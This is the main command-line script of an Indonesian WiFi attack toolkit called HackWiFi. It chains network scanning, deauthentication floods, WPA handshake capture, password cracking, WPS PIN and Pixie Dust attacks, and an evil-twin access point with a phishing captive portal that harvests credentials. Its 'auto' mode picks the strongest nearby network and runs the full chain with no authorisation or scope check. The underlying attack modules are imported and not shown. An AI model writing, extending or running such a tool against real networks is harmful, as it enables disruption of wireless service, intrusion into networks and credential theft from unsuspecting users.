#!/usr/bin/env python3
"""
main.py - HackWiFi Toolkit CLI orchestrator.

MENU INTERAKTIF (DEFAULT - jalankan tanpa argumen, pilih angka):
    python3 main.py              # buka menu interaktif (super simpel)
    python3 main.py menu         # sama, eksplisit

COMMAND CLI (untuk scripting/otomasi):
    python3 main.py scan      [--iface wlan0] [--duration 10]
    python3 main.py deauth    [--ssid NAME|--bssid MAC] [--iface wlan0] [--duration 30]
    python3 main.py handshake [--ssid NAME|--bssid MAC] [--iface wlan0] [--duration 60]
    python3 main.py crack     [--file CAPTURE] [--wordlist WORDLIST] [--mode dictionary|brute|mask]
    python3 main.py wps       [--iface wlan0] [--pixie] [--duration 300]
    python3 main.py attack    [--ssid NAME] [--iface wlan0]   # rantai penuh: scan+deauth+handshake
    python3 main.py auto      [--iface wlan0]                 # semua otomatis
    python3 main.py report    [--json] [--html] [--text]
    python3 main.py portal    [--ssid NAME] [--theme cafe|hotel|airport|corporate|social|custom] [--port 80]
    python3 main.py dashboard [--iface wlan0] [--duration N] [--snapshot]
    python3 main.py clean     [--captures] [--reports] [--yes]
    python3 main.py wordgen   [--ssid NAME] [--bssid MAC] [--extra WORD...] [--output PATH]

Jalankan `python3 main.py <command> --help` untuk opsi.
"""

import argparse
import os
import sys

from hackwifi import utils, scanner, attacks, handshake, cracker, wps, report, portal, dashboard, wordgen, menu


class IdHelpFormatter(argparse.RawDescriptionHelpFormatter):
    """Formatter bantuan argparse berbahasa Indonesia."""

    def _format_usage(self, usage, actions, groups, prefix):
        if prefix is None:
            prefix = "penggunaan: "
        return super()._format_usage(usage, actions, groups, prefix)


def build_parser():
    p = argparse.ArgumentParser(
        prog="hackwifi",
        description="HackWiFi - Toolkit Keamanan WiFi Tingkat Lanjut & Brutal",
        formatter_class=IdHelpFormatter,
        epilog=__doc__,
    )
    sub = p.add_subparsers(dest="command", required=False, title="perintah")

    # --- menu (interaktif) ---
    m = sub.add_parser("menu", help="Buka menu interaktif (default jika tanpa perintah)")
    m.add_argument("--iface", default="wlan0", help="Interface wireless default")

    # --- scan ---
    s = sub.add_parser("scan", help="Pindai jaringan WiFi di sekitar")
    s.add_argument("--iface", default="wlan0", help="Interface wireless (default: wlan0)")
    s.add_argument("--duration", type=int, default=10, help="Durasi scan dalam detik")
    s.add_argument("--sort", default="signal", choices=["signal", "channel", "ssid", "security"],
                   help="Urutkan berdasarkan signal/channel/ssid/security")
    s.add_argument("--json", action="store_true", help="Keluarkan dalam format JSON (tidak diterjemahkan)")

    # --- deauth ---
    d = sub.add_parser("deauth", help="Serangan deautentikasi")
    d.add_argument("--ssid", help="SSID target")
    d.add_argument("--bssid", help="BSSID target")
    d.add_argument("--iface", default="wlan0", help="Interface wireless")
    d.add_argument("--duration", type=int, default=30, help="Durasi serangan dalam detik")
    d.add_argument("--rate", type=int, default=32, help="Frame deauth per detik")
    d.add_argument("--clients", nargs="*", help="MAC klien tertentu")

    # --- handshake ---
    h = sub.add_parser("handshake", help="Tangkap handshake WPA 4-way")
    h.add_argument("--ssid", help="SSID target")
    h.add_argument("--bssid", help="BSSID target")
    h.add_argument("--iface", default="wlan0", help="Interface wireless")
    h.add_argument("--duration", type=int, default=60, help="Durasi capture dalam detik")
    h.add_argument("--output", default="captures", help="Direktori output")
    h.add_argument("--no-deauth", action="store_true", help="Nonaktifkan serangan deauth")
    h.add_argument("--no-brutal", action="store_true",
                   help="Capture 1 ronde saja (default: brutal — s/d 3 ronde dengan fallback hopping kanal)")

    # --- crack ---
    c = sub.add_parser("crack", help="Crack password WPA dari file capture")
    c.add_argument("--file", required=True, help="File capture (.cap/.pcap/.hcxtrace)")
    c.add_argument("--ssid", default="", help="SSID target")
    c.add_argument("--bssid", default="", help="BSSID target")
    c.add_argument("--wordlist", help="Lokasi file wordlist")
    c.add_argument("--mode", default="dictionary", choices=["dictionary", "brute", "mask", "rule"],
                   help="Metode crack (dictionary/brute/mask/rule)")
    c.add_argument("--backend", default="auto", choices=["auto", "hashcat", "aircrack", "python"],
                   help="Backend crack (auto/hashcat/aircrack/python)")
    c.add_argument("--min-length", type=int, default=8, help="Panjang minimal password")
    c.add_argument("--max-length", type=int, default=14, help="Panjang maksimal password")
    c.add_argument("--mask", default="?l?l?l?l?l?l?l?l", help="Pola mask (mis. ?l?l?l?l?l?l?l?l)")
    c.add_argument("--max-attempts", type=int, default=100_000,
                   help="Maksimal tebakan untuk backend pure-Python")

    # --- wps ---
    w = sub.add_parser("wps", help="Serangan WPS PIN / Pixie Dust")
    w.add_argument("--ssid", help="SSID target")
    w.add_argument("--bssid", help="BSSID target")
    w.add_argument("--iface", default="wlan0", help="Interface wireless")
    w.add_argument("--duration", type=int, default=300, help="Durasi serangan dalam detik")
    w.add_argument("--pixie", action="store_true", help="Gunakan serangan Pixie Dust")

    # --- attack (rantai penuh) ---
    a = sub.add_parser("attack", help="Rantai serangan penuh: scan + deauth + handshake")
    a.add_argument("--ssid", help="SSID target (pilih otomatis yang terkuat jika kosong)")
    a.add_argument("--bssid", help="BSSID target")
    a.add_argument("--iface", default="wlan0", help="Interface wireless")
    a.add_argument("--deauth-duration", type=int, default=30, help="Durasi deauth dalam detik")
    a.add_argument("--capture-duration", type=int, default=60, help="Durasi capture dalam detik")
    a.add_argument("--output", default="captures", help="Direktori output")

    # --- auto (semua otomatis) ---
    au = sub.add_parser("auto", help="Full otomatis: scan -> wordlist -> evil-twin/portal -> attack -> crack -> laporan")
    au.add_argument("--iface", default="wlan0", help="Interface wireless")
    au.add_argument("--wordlist", help="Wordlist untuk crack (dibuat otomatis jika kosong)")
    au.add_argument("--output", default="captures", help="Direktori output")
    au.add_argument("--report-dir", default="reports", help="Direktori laporan")
    au.add_argument("--no-wordgen", action="store_true", help="Lewati pembuatan wordlist otomatis")
    au.add_argument("--extra-words", nargs="*", help="Kata dasar tambahan untuk wordlist")
    au.add_argument("--evil-twin", action="store_true", help="Jalankan AP palsu evil twin")
    au.add_argument("--portal", action="store_true", help="Jalankan captive portal phishing")
    au.add_argument("--portal-theme", default="cafe", choices=list(portal.THEMES.keys()),
                    help="Tema captive portal")
    au.add_argument("--portal-port", type=int, default=8080, help="Port captive portal")
    au.add_argument("--dashboard", action="store_true", help="Tampilkan dashboard live selama berjalan")

    # --- report ---
    r = sub.add_parser("report", help="Buat laporan dari sesi (pakai JSON laporan terbaru jika ada)")
    r.add_argument("--json", action="store_true", help="Ekspor ulang ke JSON")
    r.add_argument("--html", action="store_true", help="Ekspor ulang ke HTML")
    r.add_argument("--text", action="store_true", help="Ekspor ulang ke teks")
    r.add_argument("--input", help="File JSON laporan yang sudah ada untuk diekspor ulang")

    # --- portal (captive portal phishing) ---
    pt = sub.add_parser("portal", help="Jalankan captive portal phishing untuk evil twin")
    pt.add_argument("--ssid", default="HackWiFi_Portal", help="SSID AP palsu")
    pt.add_argument("--theme", default="cafe",
                    choices=list(portal.THEMES.keys()),
                    help="Tema portal (cafe/hotel/airport/corporate/social/custom)")
    pt.add_argument("--host", default="0.0.0.0", help="Alamat bind")
    pt.add_argument("--port", type=int, default=80, help="Port listen (80 untuk captive portal)")
    pt.add_argument("--output", default="portal_captures", help="Direktori output kredensial")
    pt.add_argument("--duration", type=int, default=0, help="Jalan selama N detik (0 = sampai Ctrl+C)")
    pt.add_argument("--list-themes", action="store_true", help="Tampilkan tema yang tersedia lalu keluar")

    # --- dashboard (monitoring real-time) ---
    db = sub.add_parser("dashboard", help="Jalankan dashboard rich real-time")
    db.add_argument("--iface", default="wlan0", help="Interface wireless")
    db.add_argument("--duration", type=float, default=0, help="Jalan selama N detik (0 = sampai Ctrl+C)")
    db.add_argument("--refresh", type=float, default=1.0, help="Interval refresh dalam detik")
    db.add_argument("--snapshot", action="store_true", help="Render sekali lalu keluar (non-blocking)")

    # --- clean (hapus capture/laporan lama) ---
    cl = sub.add_parser("clean", help="Hapus hasil capture dan/atau laporan lama")
    cl.add_argument("--captures", action="store_true", help="Hapus hanya file capture")
    cl.add_argument("--reports", action="store_true", help="Hapus hanya file laporan")
    cl.add_argument("--yes", "-y", action="store_true", help="Hapus tanpa konfirmasi")

    # --- wordgen (wordlist otomatis dari SSID) ---
    wg = sub.add_parser("wordgen", help="Buat wordlist otomatis dari SSID/BSSID target")
    wg.add_argument("--ssid", help="SSID target")
    wg.add_argument("--bssid", help="BSSID target")
    wg.add_argument("--extra", nargs="*", help="Kata dasar tambahan yang dimasukkan")
    wg.add_argument("--output", default="wordlists/generated.txt", help="Lokasi file wordlist output")
    wg.add_argument("--max-words", type=int, default=20000, help="Maksimal kata yang dibuat")
    wg.add_argument("--show-sample", action="store_true", help="Tampilkan 20 kandidat pertama")

    # Lokalisasi elemen bawaan argparse (judul grup + bantuan -h)
    for parser in [p, *sub.choices.values()]:
        parser.formatter_class = IdHelpFormatter
        parser._optionals.title = "opsi"
        for action in parser._actions:
            if isinstance(action, argparse._HelpAction):
                action.help = "tampilkan pesan bantuan ini lalu keluar"

    return p


# ---------------------------------------------------------------------------
# Command handlers
# ---------------------------------------------------------------------------
def cmd_scan(args):
    utils.banner()
    nets = scanner.scan(args.iface, args.duration)
    nets = scanner.sort_networks(nets, args.sort)

    if args.json:
        import json
        print(json.dumps([n.__dict__ for n in nets], indent=2, default=str))
        return

    utils.log(f"{'SSID':<24} {'BSSID':<20} {'Kanal':<5} {'Sinyal':<8} {'Keamanan':<10}", "info", "SCAN")
    for n in nets:
        print(f"  {n.ssid:<24} {n.bssid:<20} {n.channel:<5} {n.signal:>4} dBm  {n.security_label}")
    utils.log(f"Total: {len(nets)} jaringan", "ok", "SCAN")


def _pick_target(args, nets):
    """Pick a target from args (bssid/ssid) or fall back to strongest network."""
    bssid = getattr(args, "bssid", None)
    ssid = getattr(args, "ssid", None)
    if bssid:
        for n in nets:
            if n.bssid == bssid:
                return n
        utils.log(f"BSSID {bssid} tidak ada di hasil scan; tetap dipakai.", "warn", "TARGET")
        from hackwifi.scanner import Network
        return Network(ssid=ssid or "<tidak diketahui>", bssid=bssid, source="manual")
    if ssid:
        return scanner.pick_target(nets, ssid)
    return scanner.pick_target(nets)


def cmd_deauth(args):
    utils.banner()
    utils.log("Memindai untuk menemukan target...", "info", "DEAUTH")
    nets = scanner.scan(args.iface, 10)
    target = _pick_target(args, nets)
    if not target:
        utils.log("Target tidak ditemukan. Dibatalkan.", "error", "DEAUTH")
        return
    result = attacks.deauth_attack(target, args.duration, args.iface, args.clients, args.rate)
    utils.log(f"Deauth selesai: {result}", "ok", "DEAUTH")


def cmd_handshake(args):
    utils.banner()
    utils.log("Memindai untuk menemukan target...", "info", "HANDSHAKE")
    nets = scanner.scan(args.iface, 10)
    target = _pick_target(args, nets)
    if not target:
        utils.log("Target tidak ditemukan. Dibatalkan.", "error", "HANDSHAKE")
        return
    result = handshake.capture_handshake(
        target, args.iface, args.duration, args.output,
        deauth=not args.no_deauth, brutal=not args.no_brutal
    )
    utils.log(f"Hasil tangkapan handshake: {result}", "ok" if result.get("handshake_captured") else "warn", "HANDSHAKE")


def cmd_crack(args):
    utils.banner()
    config = cracker.CrackConfig(
        mode=args.mode, wordlist=args.wordlist, backend=args.backend,
        min_length=args.min_length, max_length=args.max_length, mask=args.mask,
        max_attempts=args.max_attempts,
    )
    result = cracker.crack(args.file, args.ssid, args.bssid, config)
    if result.found:
        utils.log(f"PASSWORD DITEMUKAN: {result.password}", "ok", "CRACK")
    else:
        utils.log("Password tidak ditemukan. Coba wordlist lebih besar atau brute-force lebih lama.", "warn", "CRACK")
    utils.log(f"Statistik: {result.attempts} percobaan, {result.elapsed:.1f}s, backend={result.backend}", "info", "CRACK")


def cmd_wps(args):
    utils.banner()
    utils.log("Memindai jaringan WPS...", "info", "WPS")
    nets = scanner.scan(args.iface, 10)
    target = _pick_target(args, nets)
    if not target:
        utils.log("Target tidak ditemukan. Dibatalkan.", "error", "WPS")
        return
    if args.pixie:
        result = wps.pixie_dust_attack(target, args.iface, args.duration)
    else:
        result = wps.wps_pin_bruteforce(target, args.iface, duration=args.duration)
    utils.log(f"Hasil WPS: {result}", "ok" if result.found else "warn", "WPS")


def cmd_attack(args):
    utils.banner()
    utils.log("=== RANTAI SERANGAN PENUH ===", "attack", "CHAIN")
    utils.log("Langkah 1/3: Memindai...", "info", "CHAIN")
    nets = scanner.scan(args.iface, 10)
    target = _pick_target(args, nets)
    if not target:
        utils.log("Target tidak ditemukan. Dibatalkan.", "error", "CHAIN")
        return

    utils.log(f"Langkah 2/3: Serangan deauth ke {target.ssid} ({target.bssid})...", "attack", "CHAIN")
    attacks.deauth_attack(target, args.deauth_duration, args.iface)

    utils.log("Langkah 3/3: Menangkap handshake...", "attack", "CHAIN")
    hs = handshake.capture_handshake(target, args.iface, args.capture_duration, args.output)
    utils.log(f"Rantai serangan selesai. Handshake: {hs}", "ok" if hs.get("handshake_captured") else "warn", "CHAIN")


def cmd_auto(args):
    utils.banner()
    utils.log("=== MODE FULL OTOMATIS (v2: + wordgen + evil-twin/portal + dashboard) ===",
              "attack", "AUTO")
    report_dir = utils.ensure_dir(args.report_dir)
    utils.ensure_dir(args.output)
    session = report.SessionReport(interface=args.iface)

    # --- Dashboard (optional, background thread) ---
    dash = None
    if args.dashboard:
        try:
            import threading
            dash = dashboard.HackWiFiDashboard(interface=args.iface)
            threading.Thread(target=dash.run, kwargs={"duration": 0}, daemon=True).start()
            dash.set_status("auto-running")
            utils.log("Dashboard live dijalankan (background).", "info", "AUTO")
        except Exception as e:
            utils.log(f"Dashboard gagal dijalankan: {e}", "warn", "AUTO")
            dash = None

    # --- 1. Scan ---
    utils.log("[1/6] Memindai jaringan...", "info", "AUTO")
    nets = scanner.scan(args.iface, 10)
    for n in nets:
        session.add_network(n)
        if dash:
            dash.add_network(n)
    if not nets:
        utils.log("Tidak ada jaringan ditemukan. Tidak bisa lanjut.", "error", "AUTO")
        if dash:
            dash.stop()
        return

    # --- 2. Pick strongest target ---
    target = scanner.pick_target(nets)
    session.ssid = target.ssid
    session.bssid = target.bssid
    session.note(f"Target dipilih otomatis: {target.ssid} ({target.bssid})")
    utils.log(f"[2/6] Target dipilih: {target.ssid} ({target.bssid})", "ok", "AUTO")
    if dash:
        dash.update_attack("scan", status="done", target=target.ssid, networks=len(nets))

    # --- 3. Wordgen: auto-generate wordlist from SSID ---
    wordlist_path = args.wordlist
    if not args.no_wordgen:
        utils.log("[3/6] Membuat wordlist otomatis dari SSID...", "info", "AUTO")
        mac_clean = target.bssid.replace(":", "")
        wg_output = f"{args.output}/wordlist_{mac_clean}.txt"
        try:
            wg_result = wordgen.auto_generate(
                ssid=target.ssid, bssid=target.bssid, extra=args.extra_words,
                output=wg_output
            )
            wordlist_path = wg_result["output"]
            session.add_wordgen(wg_result)
            session.note(f"Wordlist dibuat: {wg_result['word_count']} kata -> {wg_output}")
            utils.log(f"[3/6] Wordlist: {wg_result['word_count']:,} kata -> {wg_output}", "ok", "AUTO")
            if dash:
                dash.update_attack("wordgen", status="done", words=wg_result["word_count"])
        except Exception as e:
            utils.log(f"Wordgen gagal: {e}. Pakai default.", "warn", "AUTO")
    else:
        utils.log("[3/6] Lewati wordgen (pakai wordlist yang diberikan/default).", "info", "AUTO")

    # --- 4. Evil twin + captive portal (opsional, background) ---
    if args.evil_twin or args.portal:
        utils.log("[4/6] Menjalankan evil twin / captive portal...", "attack", "AUTO")
        import threading
        portal_state = {"captured": 0}

        def _portal_runner():
            try:
                logger = portal.CredentialLogger(ssid=target.ssid,
                                                 output_dir=f"{args.output}/portal")
                app = portal.create_app(target.ssid, args.portal_theme, logger)
                # Run Flask in this thread (blocking for this thread only)
                app.run(host="0.0.0.0", port=args.portal_port, threaded=True)
            except Exception as e:
                utils.log(f"Gagal menjalankan thread portal: {e}", "warn", "AUTO")

        if args.portal:
            threading.Thread(target=_portal_runner, daemon=True).start()
            utils.log(f"Captive portal di port {args.portal_port} (tema={args.portal_theme}). "
                      f"Kredensial -> {args.output}/portal/", "info", "AUTO")
            if dash:
                dash.update_attack("portal", status="running", theme=args.portal_theme)

        if args.evil_twin:
            def _evil_twin_runner():
                try:
                    attacks.evil_twin(args.iface, ssid=target.ssid,
                                      channel=target.channel or 6, duration=0)
                except Exception as e:
                    utils.log(f"Gagal menjalankan thread evil twin: {e}", "warn", "AUTO")
            threading.Thread(target=_evil_twin_runner, daemon=True).start()
            utils.log(f"AP evil twin '{target.ssid}' dijalankan (background).", "info", "AUTO")
            if dash:
                dash.update_attack("evil_twin", status="running", ssid=target.ssid)
            session.add_attack("evil_twin", {"tool": "hostapd/scapy", "ssid": target.ssid})
        session.note(f"Evil twin + portal dijalankan (tema={args.portal_theme}, port={args.portal_port})")
    else:
        utils.log("[4/6] Lewati evil twin/portal (pakai --evil-twin / --portal).", "info", "AUTO")

    # --- 5. Deauth + handshake capture ---
    utils.log("[5/6] Serangan deauth + tangkap handshake...", "attack", "AUTO")
    if dash:
        dash.update_attack("deauth+handshake", status="running", target=target.ssid)
    attacks.deauth_attack(target, 20, args.iface)
    session.add_attack("deauth+handshake", {"tool": "auto", "target": target.ssid})
    hs = handshake.capture_handshake(target, args.iface, 60, args.output)
    session.add_handshake(hs)
    if dash:
        dash.add_handshake(hs)
        dash.update_attack("deauth+handshake",
                           status="done" if hs.get("handshake_captured") else "failed",
                           captured=hs.get("handshake_captured", False))

    # --- 6. Crack using generated wordlist ---
    if hs.get("handshake_captured"):
        utils.log("[6/6] Melakukan crack handshake dengan wordlist...", "crack", "AUTO")
        if dash:
            dash.update_attack("crack", status="running")
        config = cracker.CrackConfig(wordlist=wordlist_path, mode="dictionary")
        result = cracker.crack(hs.get("capture_file", ""), target.ssid, target.bssid, config)
        session.add_crack(result)
        if dash:
            dash.add_crack(result)
        if result.found:
            utils.log(f"[6/6] PASSWORD DITEMUKAN: {result.password}", "ok", "AUTO")
        else:
            utils.log("[6/6] Password tidak ditemukan (coba --extra-words atau wordlist lebih besar).",
                      "warn", "AUTO")
    else:
        utils.log("[6/6] Lewati crack (tidak ada handshake tertangkap).", "warn", "AUTO")

    # --- Report ---
    utils.log("Membuat laporan (JSON/HTML/TXT)...", "info", "AUTO")
    stamp = utils.now_stamp()
    session.export_json(f"{report_dir}/hackwifi_{stamp}.json")
    session.export_html(f"{report_dir}/hackwifi_{stamp}.html")
    session.export_text(f"{report_dir}/hackwifi_{stamp}.txt")
    if dash:
        dash.set_status("complete")
        dash.stop()
    utils.log(f"=== MODE AUTO SELESAI === Direktori laporan: {report_dir}/", "ok", "AUTO")


def cmd_report(args):
    utils.banner()
    import glob, json, os
    # Find latest report JSON if not specified
    input_path = args.input
    if not input_path:
        candidates = sorted(glob.glob("reports/hackwifi_*.json")) or sorted(glob.glob("hackwifi_report*.json"))
        if not candidates:
            utils.log("Tidak ada laporan tersimpan. Jalankan 'auto' atau 'attack' dulu.", "warn", "REPORT")
            return
        input_path = candidates[-1]

    utils.log(f"Memuat laporan: {input_path}", "info", "REPORT")
    with open(input_path) as f:
        data = json.load(f)

    session = report.SessionReport(
        ssid=data["session"]["ssid"], bssid=data["session"]["bssid"],
        interface=data["session"]["interface"]
    )
    session.networks = data.get("networks", [])
    session.attacks = data.get("attacks", [])
    session.handshakes = data.get("handshakes", [])
    session.cracks = data.get("cracks", [])
    session.wps = data.get("wps", [])
    session.notes = data.get("notes", [])

    base = os.path.splitext(input_path)[0]
    if args.json or not (args.html or args.text):
        session.export_json(base + ".json")
    if args.html or not (args.json or args.text):
        session.export_html(base + ".html")
    if args.text:
        session.export_text(base + ".txt")


def cmd_portal(args):
    """Launch captive portal phishing."""
    utils.banner()
    if args.list_themes:
        utils.log("Tema portal tersedia:", "info", "PORTAL")
        for t in portal.list_themes():
            utils.log(f"  {t['key']:<12} {t['name']:<30} kolom: {', '.join(t['fields'])}", "info", "PORTAL")
        return
    utils.log(f"Captive portal: SSID='{args.ssid}' tema='{args.theme}' port={args.port}", "attack", "PORTAL")
    utils.log("Tips: pasangkan dengan serangan 'evil_twin'. Arahkan DNS/HTTP ke portal ini.", "info", "PORTAL")
    summary = portal.run_portal(
        ssid=args.ssid, theme=args.theme, host=args.host, port=args.port,
        output_dir=args.output, block_duration=args.duration
    )
    utils.log(f"Ringkasan portal: {summary}", "ok", "PORTAL")


def cmd_clean(args):
    """Hapus file capture dan/atau laporan lama (biar folder tidak menyemak)."""
    cfg = menu.Config.load()
    kind = "all"
    if args.captures and not args.reports:
        kind = "captures"
    elif args.reports and not args.captures:
        kind = "reports"
    files = menu._cleanup_files(cfg, kind)
    if not files:
        utils.log("Tidak ada file untuk dihapus.", "info", "CLEAN")
        return
    total = menu._files_total_size(files)
    utils.log(f"Akan menghapus {len(files)} file ({menu._human_size(total)}) — jenis: {kind}",
              "warn", "CLEAN")
    if not args.yes:
        if not sys.stdin.isatty():
            utils.log("Mode non-interaktif: tambahkan --yes untuk menghapus.", "warn", "CLEAN")
            return
        try:
            ans = input(f"  Hapus permanen {len(files)} file? [y/t]: ").strip().lower()
        except (EOFError, KeyboardInterrupt):
            return
        if not ans.startswith(("y", "t")):
            utils.log("Dibatalkan.", "warn", "CLEAN")
            return
    removed, freed, errors = menu._delete_files(files)
    for f in files[:40]:
        utils.log(f"dihapus: {os.path.basename(f)}", "info", "CLEAN")
    if len(files) > 40:
        utils.log(f"... dan {len(files) - 40} file lain", "info", "CLEAN")
    utils.log(f"Dihapus {removed}/{len(files)} file · {menu._human_size(freed)} dibebaskan",
              "ok" if not errors else "warn", "CLEAN")
    for err in errors:
        utils.log(err, "error", "CLEAN")


def cmd_dashboard(args):
    """Launch the hacker-UI live dashboard (auto scan, q/Esc to quit)."""
    cfg = menu.Config.load()
    if args.iface:
        cfg.interface = args.iface
    theme = cfg.theme

    if args.snapshot:
        # Non-blocking snapshot render
        dash = dashboard.HackWiFiDashboard(
            interface=args.iface, refresh_rate=args.refresh, theme=theme,
            scan_duration=cfg.scan_duration, output_dir=cfg.output_dir,
            report_dir=cfg.report_dir)
        prev_sink = utils.set_log_sink(lambda level, tag, msg: None)
        try:
            nets = scanner.scan(args.iface, min(5, cfg.scan_duration))
            dash.add_networks(nets)
            dash.set_status("snapshot")
            dash._log_event("ok", f"Snapshot: {len(nets)} jaringan", "DASH")
        except Exception as exc:
            dash._log_event("error", f"Snapshot gagal: {exc}", "DASH")
        finally:
            utils.set_log_sink(prev_sink)
        dash.render_once()
        return

    dash = dashboard.HackWiFiDashboard(
        interface=args.iface, refresh_rate=args.refresh, theme=theme,
        scan_duration=cfg.scan_duration, output_dir=cfg.output_dir,
        report_dir=cfg.report_dir)
    dash.run(duration=args.duration)


def cmd_wordgen(args):
    """Auto-generate wordlist from target SSID/BSSID."""
    utils.banner()
    if not args.ssid and not args.bssid:
        utils.log("Berikan --ssid dan/atau --bssid untuk membuat wordlist bertarget.", "warn", "WORDGEN")
        # Demo dengan contoh
        args.ssid = "CoffeeShopWiFi"
        args.extra = args.extra or ["coffee", "wifi"]
        utils.log(f"Tidak ada target; pakai demo SSID='{args.ssid}' extra={args.extra}", "info", "WORDGEN")

    result = wordgen.auto_generate(
        ssid=args.ssid or "", bssid=args.bssid or "", extra=args.extra,
        output=args.output, max_words=args.max_words
    )
    utils.log(f"Menghasilkan {result['word_count']:,} kandidat password -> {result['output']}", "ok", "WORDGEN")
    if args.show_sample:
        utils.log("Contoh kandidat (20 pertama):", "info", "WORDGEN")
        for w in result["sample"][:20]:
            utils.log(f"  {w}", "info", "WORDGEN")
    utils.log(f"Pakai dengan: python3 main.py crack --file CAP --wordlist {result['output']}", "info", "WORDGEN")


def cmd_menu(args):
    """Launch the interactive menu (default when no command given)."""
    iface = getattr(args, "iface", None)
    if iface:
        cfg = menu.Config.load()
        cfg.interface = iface
        cfg.save()
    menu.run()


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------
def main():
    parser = build_parser()
    args = parser.parse_args()

    # Resolve the wireless interface: if the default/config name (wlan0)
    # doesn't exist, auto-pick the real adapter (USB dongles are often wlx...).
    if getattr(args, "iface", None):
        args.iface = scanner.resolve_interface(args.iface)

    # No command -> launch the interactive menu (super-simple default)
    if args.command is None:
        menu.run()
        return

    handlers = {
        "menu": cmd_menu,
        "scan": cmd_scan,
        "deauth": cmd_deauth,
        "handshake": cmd_handshake,
        "crack": cmd_crack,
        "wps": cmd_wps,
        "attack": cmd_attack,
        "auto": cmd_auto,
        "report": cmd_report,
        "portal": cmd_portal,
        "dashboard": cmd_dashboard,
        "clean": cmd_clean,
        "wordgen": cmd_wordgen,
    }

    handler = handlers.get(args.command)
    if not handler:
        parser.print_help()
        sys.exit(1)

    try:
        handler(args)
    except KeyboardInterrupt:
        utils.log("\nDibatalkan oleh pengguna. Keluar.", "warn", "EXIT")
        sys.exit(130)
    except Exception as e:
        utils.log(f"Kesalahan tak terduga: {e}", "error", "EXIT")
        raise


if __name__ == "__main__":
    main()